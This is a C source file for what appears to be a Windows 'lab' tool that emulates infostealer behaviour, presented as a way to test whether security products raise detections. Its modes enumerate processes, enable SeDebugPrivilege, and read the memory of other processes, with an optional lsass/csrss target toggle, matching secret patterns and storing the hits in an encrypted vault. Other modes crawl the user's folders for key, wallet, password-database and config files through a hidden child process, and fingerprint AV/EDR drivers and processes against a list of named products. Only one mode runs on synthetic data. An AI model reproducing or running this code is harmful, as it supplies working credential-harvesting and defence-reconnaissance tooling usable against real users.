#include "lab.h"
#include <tlhelp32.h>
#include <stdio.h>
#include <bcrypt.h>
#include <psapi.h>

volatile LONG g_Stop = 0;

typedef struct { wchar_t path[MAX_PATH]; int depth; } DirEntW;
#define MAXP 4096
static DWORD g_pids[MAXP]; static int g_npids;

static int buildPidList(void){
    g_npids=0;
    HANDLE s=CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);
    if(s==INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe={0}; pe.dwSize=sizeof(pe);
    if(Process32FirstW(s,&pe)){
        do{ if(g_npids<MAXP) g_pids[g_npids++]=pe.th32ProcessID; }while(Process32NextW(s,&pe));
    }
    CloseHandle(s);
    return g_npids;
}

static const char* wantName(DWORD pid,char* out,int n){
    HANDLE s=CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS,0);
    if(s!=INVALID_HANDLE_VALUE){ PROCESSENTRY32W pe={0}; pe.dwSize=sizeof(pe);
        if(Process32FirstW(s,&pe)) do{ if(pe.th32ProcessID==pid){ WideCharToMultiByte(CP_UTF8,0,pe.szExeFile,-1,out,n,NULL,NULL); CloseHandle(s); return out; } }while(Process32NextW(s,&pe));
        CloseHandle(s); }
    strcpy_s(out,n,"?"); return out;
}

static int hot(DWORD pid){
    char nm[64]; wantName(pid,nm,sizeof(nm));
    const char* hotn[]={"lsass.exe","csrss.exe","winlogon.exe","services.exe","smss.exe","MsMpEng.exe","lsaiso.exe",0};
    for(int i=0;hotn[i];i++) if(_stricmp(nm,hotn[i])==0) return 1;
    return 0;
}

/* ---------------- MODE 0: enumeration ------------------------------- */
static void modeEnum(void){
    int n=buildPidList();
    LabLog(L"[enum] %d processes visible",n);
    for(int i=0;i<n && !g_Stop;i++){
        char nm[64]; wantName(g_pids[i],nm,sizeof(nm));
        LabLog(L"[enum] pid=%5lu  %hs",g_pids[i],nm);
        VaultPutText(g_pids[i],"enum",nm);
    }
}

/* ---------------- MODE 1: access fan-out ---------------------------- */
static void modeAccess(void){
    int n=buildPidList();
    LabLog(L"[access] attempting OpenProcess(0x0410) on %d pids",n);
    int ok=0;
    for(int i=0;i<n && !g_Stop;i++){
        DWORD pid=g_pids[i];
        HANDLE h=OpenProcess(PROCESS_QUERY_INFORMATION|PROCESS_VM_READ,FALSE,pid);
        if(h){ ok++;
            char nm[64]; wantName(pid,nm,sizeof(nm));
            LabLog(L"[access] GRANTED pid=%lu %hs",pid,nm);
            VaultPutText(pid,"access-ok",nm);
            CloseHandle(h);
        }
    }
    LabLog(L"[access] granted on %d/%d processes",ok,n);
}

/* ---------------- MODE 2: token privilege --------------------------- */
static void modeToken(void){
    HANDLE tok; if(!OpenProcessToken(GetCurrentProcess(),TOKEN_ADJUST_PRIVILEGES|TOKEN_QUERY,&tok)){ LabLog(L"[token] OpenProcessToken failed %lu",GetLastError()); return; }
    LUID luid; if(!LookupPrivilegeValueW(NULL,L"SeDebugPrivilege",&luid)){ LabLog(L"[token] LookupPrivilegeValueW failed %lu",GetLastError()); CloseHandle(tok); return; }
    TOKEN_PRIVILEGES tp; tp.PrivilegeCount=1; tp.Privileges[0].Luid=luid; tp.Privileges[0].Attributes=SE_PRIVILEGE_ENABLED;
    SetLastError(0);
    BOOL r=AdjustTokenPrivileges(tok,FALSE,&tp,0,NULL,NULL);
    LabLog(L"[token] SeDebug enable=%d lastError=%lu",r,GetLastError());
    VaultPutText(GetCurrentProcessId(),"token",r?"SeDebugPrivilege enabled":"denied");
    CloseHandle(tok);
}

/* ---------------- MODE 3: memory sweep ------------------------------ */
#define INBUF_SZ (1u<<20)
#define OVL 4095
static BYTE* g_inbuf; static BYTE* g_seen; static ULONG64 g_seenN; static ULONG64 g_budgetBytes, g_scannedTotal; static ULONG64 g_budgetLimit = (512ull<<20);

static BOOL readable(const MEMORY_BASIC_INFORMATION* m){
    if(m->State!=MEM_COMMIT) return FALSE;
    if(m->Protect==0) return FALSE;
    if(m->Protect & (PAGE_NOACCESS|PAGE_GUARD)) return FALSE;
    return TRUE;
}
static ULONG64 fnv(const BYTE* p,SIZE_T n){ ULONG64 h=0xcbf29ce484222325ULL; for(SIZE_T i=0;i<n;i++){ h^=p[i]; h*=0x100000001b3ULL; } return h|1; }
static int dedupe(const BYTE* p,SIZE_T n){
    ULONG64 h=fnv(p,n);
    if(g_seenN>=900000) return 1;
    ULONG64 i=h&0xFFFFF;
    for(int k=0;k<8;k++){ if(!g_seen[i*8]){ g_seen[i*8]=h; g_seenN++; return 1; } if(g_seen[i*8]==h) return 0; i=(i+1)&0xFFFFF; }
    return 1;
}

static void sweepProc(DWORD pid,ScanEngine* eng){
    HANDLE h=OpenProcess(PROCESS_QUERY_INFORMATION|PROCESS_VM_READ,FALSE,pid);
    if(!h){ if(hot(pid)) LabLog(L"[mem] DENIED hot pid=%lu",pid); return; }
    ULONG64 base=0; SIZE_T total=0; int hits=0;
    MEMORY_BASIC_INFORMATION mbi;
    while(!g_Stop && VirtualQueryEx(h,(LPCVOID)base,&mbi,sizeof(mbi))){
        SIZE_T sz=mbi.RegionSize;
        if(readable(&mbi)){
            ULONG64 a=base, end=base+sz;
            while(!g_Stop && a<end && g_scannedTotal<g_budgetLimit){
                SIZE_T want=(end-a>INBUF_SZ)?INBUF_SZ:(SIZE_T)(end-a);
                SIZE_T got=0;
                if(!ReadProcessMemory(h,(LPCVOID)a,g_inbuf,want,&got)||!got){ a+=want; continue; }
                total+=got; g_scannedTotal+=got;
                SIZE_T acc=got;
                if(a+got<end && got>OVL) acc=got-OVL;
                for(SIZE_T i=0;i<acc;i++){
                    SIZE_T ml;
                    if(EngineMatch(eng,g_inbuf,got,i,&ml)){
                        if(ml<10) ml=10;
                        if(dedupe(g_inbuf+i,ml)){ hits++; VaultPutRecord(pid,a+i,g_inbuf+i,(WORD)(ml>250?250:ml)); }
                        i+=ml-1;
                    }
                }
                a+=acc;
            }
        }
        ULONG64 nb=base+sz; if(nb<=base) break; base=nb;
    }
    CloseHandle(h);
    if(total) LabLog(L"[mem] pid=%lu scanned %.1f MB hits=%d",pid,total/1048576.0,hits);
    if(g_scannedTotal>=g_budgetLimit) LabLog(L"[mem] BUDGET reached (%.0f MB total) - stopping sweep",g_scannedTotal/1048576.0);
}

static void modeMemory(const LabJob* j){
    ScanEngine* eng=EngineCompile(j->pattern);
    g_inbuf=(BYTE*)VirtualAlloc(NULL,INBUF_SZ,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE);
    g_seen=(BYTE*)VirtualAlloc(NULL,8*1024*1024,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE);
    if(!g_inbuf||!g_seen){ LabLog(L"[mem] alloc failed"); return; }
    g_scannedTotal=0;
    if(j->budgetMB>0) g_budgetLimit=(ULONG64)j->budgetMB<<20;
    LabLog(L"[mem] budget=%.0f MB total across all targets",g_budgetLimit/1048576.0);
    int n=buildPidList();
    if(j->hotTargets) LabLog(L"[mem] hot-target sweep enabled (lsass/csrss family)");
    for(int i=0;i<n && !g_Stop;i++){
        if(g_scannedTotal>=g_budgetLimit) break;
        DWORD pid=g_pids[i];
        if(j->onlyPid && pid!=j->onlyPid) continue;
        if(pid==GetCurrentProcessId()||pid<=4) continue;
        if(!j->hotTargets && hot(pid)) { LabLog(L"[mem] skip hot pid=%lu (toggle off)",pid); continue; }
        sweepProc(pid,eng);
    }
    char summ[128]; _snprintf_s(summ,sizeof(summ),_TRUNCATE,"pattern=%s seen=%llu",j->pattern,g_seenN);
    VaultPutText(0,"mem-summary",summ);
    VirtualFree(g_inbuf,0,MEM_RELEASE); VirtualFree(g_seen,0,MEM_RELEASE);
    EngineFree(eng);
}

/* ---------------- MODE 4: file/content walk ------------------------- */
/* A minifilter doing synchronous cloud recall can wedge ANY file call in
   the process (enumeration, open, read) and those calls are not cancellable.
   So the traversal runs in a CHILD process; the parent supervises with a
   deadline, kills the child if it stalls, and then imports the child's
   plaintext hit-file into the parent's AES-GCM vault itself. The child never
   holds a vault key, so a death mid-walk cannot leave decryptable data. */

static ULONG64 g_fwalkCap=2000, g_fwalkDirCap=3000;
#define FWDEPTH 6
int g_headless;
static ScanEngine* g_feng;

typedef struct { DWORD pid; ULONG64 va; WORD len; } WHdr;

static BOOL skipAttr(DWORD a){
    if(a & FILE_ATTRIBUTE_REPARSE_POINT) return TRUE;
    if(a & FILE_ATTRIBUTE_OFFLINE) return TRUE;
    if(a & FILE_ATTRIBUTE_RECALL_ON_DATA_ACCESS) return TRUE;
    if(a & FILE_ATTRIBUTE_RECALL_ON_OPEN) return TRUE;
    return FALSE;
}

static const wchar_t* g_keepExt[]={L"txt",L"json",L"kdbx",L"csv",L"log",L"env",L"sql",L"md",L"xml",L"yml",L"yaml",
    L"ini",L"conf",L"config",L"pem",L"key",L"pfx",L"crt",L"properties",L"bak",L"dat",L"notes",L"rtf",L"doc",L"docx",
    L"xls",L"xlsx",L"pdf",L"wallet",L"ldat",L"pgp",L"kwallet",L"ps1",L"bat",L"cmd",L"vbs",L"yml",0};

static BOOL interestingExt(const wchar_t* name){
    const wchar_t* dot=wcsrchr(name,L'.'); if(!dot) return FALSE;
    for(int i=0;g_keepExt[i];i++) if(_wcsicmp(dot+1,g_keepExt[i])==0) return TRUE;
    return FALSE;
}

/* ---- child: walk + write plaintext hits ---- */
static void modeFileWalkChild(const LabJob* j){
    g_feng=EngineCompile(j->pattern);
    HANDLE hits=CreateFileW(j->walkOut,GENERIC_WRITE,FILE_SHARE_READ,NULL,CREATE_ALWAYS,0,NULL);
    if(hits==INVALID_HANDLE_VALUE){ LabLog(L"[walk-child] hits file open failed %lu",GetLastError()); EngineFree(g_feng); return; }

    WCHAR home[MAX_PATH];
    BOOL flat = j->rootDir[0]!=0;
    if(flat) wcsncpy_s(home,MAX_PATH,j->rootDir,_TRUNCATE);
    else if(!GetEnvironmentVariableW(L"USERPROFILE",home,MAX_PATH)){ CloseHandle(hits); EngineFree(g_feng); return; }

    const wchar_t* sub[]={L"Desktop",L"Documents",L"Downloads",L"Pictures",L"Music",L"Videos",0};
    DirEntW* q=(DirEntW*)HeapAlloc(GetProcessHeap(),HEAP_ZERO_MEMORY,(SIZE_T)g_fwalkDirCap*sizeof(DirEntW));
    if(!q){ CloseHandle(hits); EngineFree(g_feng); return; }
    size_t head=0,tail=0;
    if(flat){ wcsncpy_s(q[tail].path,MAX_PATH,home,_TRUNCATE); q[tail].depth=0; tail++; }
    else for(int s=0;sub[s] && tail<(size_t)g_fwalkDirCap;s++){
        swprintf_s(q[tail].path,MAX_PATH,L"%s\\%s",home,sub[s]); q[tail].depth=0; tail++;
    }
    LabLog(L"[walk-child] root=%ls depth<=%d ext-allowlist cap=%llu",home,FWDEPTH,j->fileCap);

    static BYTE buf[16384]; SIZE_T ml=0; ULONG64 nf=0,nh=0;
    while(head<tail && nf<j->fileCap){
        DirEntW cur=q[head++];
        WCHAR pat[MAX_PATH]; swprintf_s(pat,MAX_PATH,L"%s\\*",cur.path);
        WIN32_FIND_DATAW fd;
        HANDLE h=FindFirstFileExW(pat,FindExInfoBasic,&fd,FindExSearchNameMatch,NULL,FIND_FIRST_EX_LARGE_FETCH);
        if(h==INVALID_HANDLE_VALUE) continue;
        do{
            if(nf>=j->fileCap) break;
            if(fd.cFileName[0]==L'.') continue;
            if(skipAttr(fd.dwFileAttributes)) continue;
            WCHAR full[MAX_PATH]; swprintf_s(full,MAX_PATH,L"%s\\%s",cur.path,fd.cFileName);
            if(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY){
                if(!wcscmp(fd.cFileName,L"AppData")||!wcscmp(fd.cFileName,L"node_modules")||!wcscmp(fd.cFileName,L"Windows")) continue;
                if(cur.depth+1<FWDEPTH && tail<(size_t)g_fwalkDirCap){
                    wcsncpy_s(q[tail].path,MAX_PATH,full,_TRUNCATE); q[tail].depth=cur.depth+1; tail++;
                }
                continue;
            }
            if(fd.nFileSizeLow==0 || fd.nFileSizeLow>524288) continue;
            if(!interestingExt(fd.cFileName)) continue;
            HANDLE f=CreateFileW(full,GENERIC_READ,
                FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE,NULL,OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL|FILE_FLAG_SEQUENTIAL_SCAN|FILE_FLAG_OPEN_NO_RECALL,NULL);
            if(f==INVALID_HANDLE_VALUE) continue;
            nf++;
            DWORD got=0;
            if(ReadFile(f,buf,sizeof(buf),&got,NULL)&&got){
                for(DWORD i=0;i<got;i++){
                    if(EngineMatch(g_feng,buf,got,i,&ml)){
                        WHdr wh={0,0,(WORD)(ml>250?250:ml)};
                        DWORD w=0; WriteFile(hits,&wh,sizeof(wh),&w,NULL);
                        WriteFile(hits,buf+i,wh.len,&w,NULL);
                        nh++;
                        i+=(DWORD)ml-1;
                        break;
                    }
                }
            }
            CloseHandle(f);
        }while(FindNextFileW(h,&fd));
        FindClose(h);
        if(nf && nf%50==0) LabLog(L"[walk-child] %llu files / %llu hits",nf,nh);
    }
    HeapFree(GetProcessHeap(),0,q);
    CloseHandle(hits);
    LabLog(L"[walk-child] done: %llu files, %llu hits",nf,nh);
    EngineFree(g_feng); g_feng=NULL;
}

/* ---- parent: supervise child then import its hits into the vault ---- */
static void modeFileWalk(const LabJob* j){
    WCHAR self[MAX_PATH]; GetModuleFileNameW(NULL,self,MAX_PATH);
    WCHAR tmpl[MAX_PATH]; GetTempPathW(MAX_PATH,tmpl);
    DWORD pid=GetCurrentProcessId();
    WCHAR logp[MAX_PATH], hitsp[MAX_PATH];
    swprintf_s(logp,MAX_PATH,L"%sarchlab_walk_%lu.log",tmpl,pid);
    swprintf_s(hitsp,MAX_PATH,L"%sarchlab_hits_%lu.bin",tmpl,pid);

    DWORD secs=(j->timeLimit?j->timeLimit:30);
    WCHAR cmd[(MAX_PATH*4)+256];
    swprintf_s(cmd,ARRAYSIZE(cmd),
        L"\"%s\" --mode 41 --child-walk --pattern \"%hs\" --files %lu --timeout %lu --root \"%ls\" --hits \"%ls\"",
        self, j->pattern, (unsigned long)(j->fileCap?j->fileCap:2000), (unsigned long)secs,
        j->rootDir[0]?j->rootDir:L"", hitsp);

    SECURITY_ATTRIBUTES sa={sizeof(sa),NULL,TRUE};
    HANDLE hlog=CreateFileW(logp,GENERIC_WRITE|GENERIC_READ,FILE_SHARE_READ|FILE_SHARE_WRITE,&sa,
        CREATE_ALWAYS,FILE_ATTRIBUTE_NORMAL,NULL);
    if(hlog==INVALID_HANDLE_VALUE){ LabLog(L"[walk] cannot create child log"); return; }

    STARTUPINFOW si={0}; si.cb=sizeof(si);
    si.dwFlags=STARTF_USESTDHANDLES|STARTF_USESHOWWINDOW;
    si.wShowWindow=SW_HIDE;
    si.hStdOutput=hlog; si.hStdError=hlog; si.hStdInput=GetStdHandle(STD_INPUT_HANDLE);
    PROCESS_INFORMATION pi={0};
    LabLog(L"[walk] spawning isolated child walker (timeout %lus)",(unsigned long)secs);
    if(!CreateProcessW(NULL,cmd,NULL,NULL,TRUE,CREATE_NO_WINDOW,NULL,NULL,&si,&pi)){
        LabLog(L"[walk] CreateProcess failed %lu",GetLastError());
        CloseHandle(hlog); return;
    }
    CloseHandle(hlog);

    DWORD r=WaitForSingleObject(pi.hProcess,(secs+5)*1000);
    if(r==WAIT_TIMEOUT){
        LabLog(L"[walk] child wedged in an FS/filter call - terminating");
        TerminateProcess(pi.hProcess,9);
        WaitForSingleObject(pi.hProcess,5000);
    } else {
        DWORD code=0; GetExitCodeProcess(pi.hProcess,&code);
        LabLog(L"[walk] child exited (code %lu)",code);
    }
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);

    /* replay child log */
    HANDLE f=CreateFileW(logp,GENERIC_READ,FILE_SHARE_READ|FILE_SHARE_WRITE,NULL,OPEN_EXISTING,0,NULL);
    if(f!=INVALID_HANDLE_VALUE){
        char rb[8192]; DWORD got=0;
        while(ReadFile(f,rb,sizeof(rb)-1,&got,NULL)&&got){
            rb[got]=0; char* line=rb; char* nl;
            while((nl=strchr(line,'\n'))!=NULL){
                *nl=0;
                size_t L=strlen(line); if(L&&line[L-1]=='\r') line[L-1]=0;
                if(*line){ wchar_t w[1024]; MultiByteToWideChar(CP_UTF8,0,line,-1,w,1024); LabLog(L"%ls",w); }
                line=nl+1;
            }
        }
        CloseHandle(f);
    }

    /* import child hits into the parent vault */
    HANDLE hh=CreateFileW(hitsp,GENERIC_READ,FILE_SHARE_READ,NULL,OPEN_EXISTING,0,NULL);
    ULONG64 imported=0;
    if(hh!=INVALID_HANDLE_VALUE){
        WHdr wh;
        while(1){
            DWORD g2=0;
            if(!ReadFile(hh,&wh,sizeof(wh),&g2,NULL) || g2!=sizeof(wh)) break;
            if(wh.len==0||wh.len>4096) break;
            BYTE payload[4096];
            if(!ReadFile(hh,payload,wh.len,&g2,NULL) || g2!=wh.len) break;
            if(VaultPutRecord(0,0,payload,wh.len)) imported++;
        }
        CloseHandle(hh);
    }
    DeleteFileW(hitsp); DeleteFileW(logp);
    LabLog(L"[walk] imported %llu hits into vault",imported);
    VaultPutText(0,"walk-summary","supervised");
    LabLog(L"[walk] supervised walk complete");
}
/* ---------------- MODE 6: AV/EDR presence probe --------------------- */
static void modeProbe(void){
    HMODULE amsi=LoadLibraryW(L"amsi.dll");
    LabLog(L"[probe] amsi.dll loadable: %ls", amsi?L"YES (script scanning stack present)":L"no");
    if(amsi) FreeLibrary(amsi);
    HMODULE mp=LoadLibraryW(L"MpClient.dll");
    LabLog(L"[probe] MpClient.dll (Defender engine) loadable: %ls", mp?L"YES":L"no");
    if(mp) FreeLibrary(mp);

    LPVOID bases[4096]; DWORD need=0;
    int found=0; DWORD n=0;
    if(EnumDeviceDrivers(bases,sizeof(bases),&need)){
        n=need/sizeof(LPVOID);
        const char* known[]={"WdFilter.sys","WdNisDrv.sys","WdBoot.sys","klif.sys","klflt.sys","klhk.sys","eamonm.sys",
            "ehdrv.sys","csagent.sys","SymEFA.sys","SymELAM.sys","mfehidk.sys","mfeamsr.sys","hmpalert.sys","Trufos.sys",
            "atc.sys","avckf.sys","bmdrv.sys","SentinelAgent.sys","cb.sys","cyoptics.sys","edrdrv.sys","pgsdoor.sys",0};
        for(DWORD i=0;i<n;i++){
            WCHAR nm[MAX_PATH]={0};
            if(!GetDeviceDriverBaseNameW(bases[i],nm,MAX_PATH)) continue;
            char a[MAX_PATH]; WideCharToMultiByte(CP_UTF8,0,nm,-1,a,sizeof(a),NULL,NULL);
            for(int k=0;known[k];k++) if(_stricmp(a,known[k])==0){ LabLog(L"[probe] kernel filter present: %hs",a); found++; break; }
        }
    } else LabLog(L"[probe] EnumDeviceDrivers not permitted at this integrity level");

    const char* avproc[]={"MsMpEng.exe","MsSense.exe","NisSrv.exe","avp.exe","avpui.exe","ekrn.exe","egui.exe",
        "CSFalconService.exe","CSFalconContainer.exe","savservice.exe","smc.exe","ccSvcHst.exe","mfemms.exe",
        "mfevtps.exe","mcshield.exe","masvc.exe","SentinelAgent.exe","SentinelServiceHost.exe","CylanceSvc.exe",
        "cb.exe","RepMgr.exe","hmpalert.exe","TMBMSRV.exe","bdagent.exe","vsserv.exe","PSANHost.exe","SAVAdminService.exe",0};
    int pfound=0;
    int np=buildPidList();
    for(int i=0;i<np;i++){
        char nm[64]; wantName(g_pids[i],nm,sizeof(nm));
        for(int k=0;avproc[k];k++) if(_stricmp(nm,avproc[k])==0){
            LabLog(L"[probe] security process running: %hs (pid %lu)",nm,g_pids[i]); pfound++; break;
        }
    }

    DWORD d=0,s2=sizeof(d),type=0; HKEY k;
    if(RegOpenKeyExW(HKEY_LOCAL_MACHINE,L"SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection",0,KEY_READ,&k)==ERROR_SUCCESS){
        if(RegQueryValueExW(k,L"DisableRealtimeMonitoring",NULL,&type,(LPBYTE)&d,&s2)==ERROR_SUCCESS)
            LabLog(L"[probe] Defender DisableRealtimeMonitoring=%lu (0 = real-time ON)",d);
        RegCloseKey(k);
    }

    LabLog(L"[probe] %lu driver objects / %d av-edr filter drivers / %d av processes",n,found,pfound);
    char summ[160]; _snprintf_s(summ,sizeof(summ),_TRUNCATE,"drivers=%d procs=%d",found,pfound);
    VaultPutText(0,"probe",summ);
    LabLog(L"[probe] verdict: %hs", (found+pfound)
        ? "AV/EDR STACK PRESENT - run the behavior modes and watch for detections"
        : "no AV/EDR signature found - detections will not fire here");
}
/* ---------------- MODE 5: synthetic (no real data) ------------------ */
static void modeSynth(const LabJob* j){
    ScanEngine* eng=EngineCompile(j->pattern);
    const char* corpus[]={"session_token=abc123XYZ","Bearer eyJTESTTESTTESTTEST",
        "password=hunter2","AKIATESTTESTTESTTEST","sk_live_TESTTESTTESTTESTTEST","-----BEGIN RSA PRIVATE KEY-----",
        "discord.com/api/webhooks/123/abc",0};
    for(int c=0;corpus[c] && !g_Stop;c++){
        const BYTE* p=(const BYTE*)corpus[c]; SIZE_T L=strlen(corpus[c]), ml;
        for(SIZE_T i=0;i<L;i++){ if(EngineMatch(eng,p,L,i,&ml)){ LabLog(L"[synth] hit at %llu len %llu -> %hs",(unsigned long long)i,(unsigned long long)ml,corpus[c]); VaultPutRecord(0,i,p+i,(WORD)min(ml,(SIZE_T)250)); i+=ml-1; } }
    }
    EngineFree(eng);
    LabLog(L"[synth] done - all strings are synthetic");
}

void LabRunJob(const LabJob* j){
    switch(j->mode){
        case MODE_ENUM: modeEnum(); break;
        case MODE_ACCESS: modeAccess(); break;
        case MODE_TOKEN: modeToken(); break;
        case MODE_MEMORY: modeMemory(j); break;
        case MODE_FILEWALK: modeFileWalk(j); break;
        case 41: modeFileWalkChild(j); break;
        case MODE_SYNTH: modeSynth(j); break;
        case MODE_PROBE: modeProbe(); break;
    }
    LabLog(L"[job] mode %d complete",j->mode);
}






































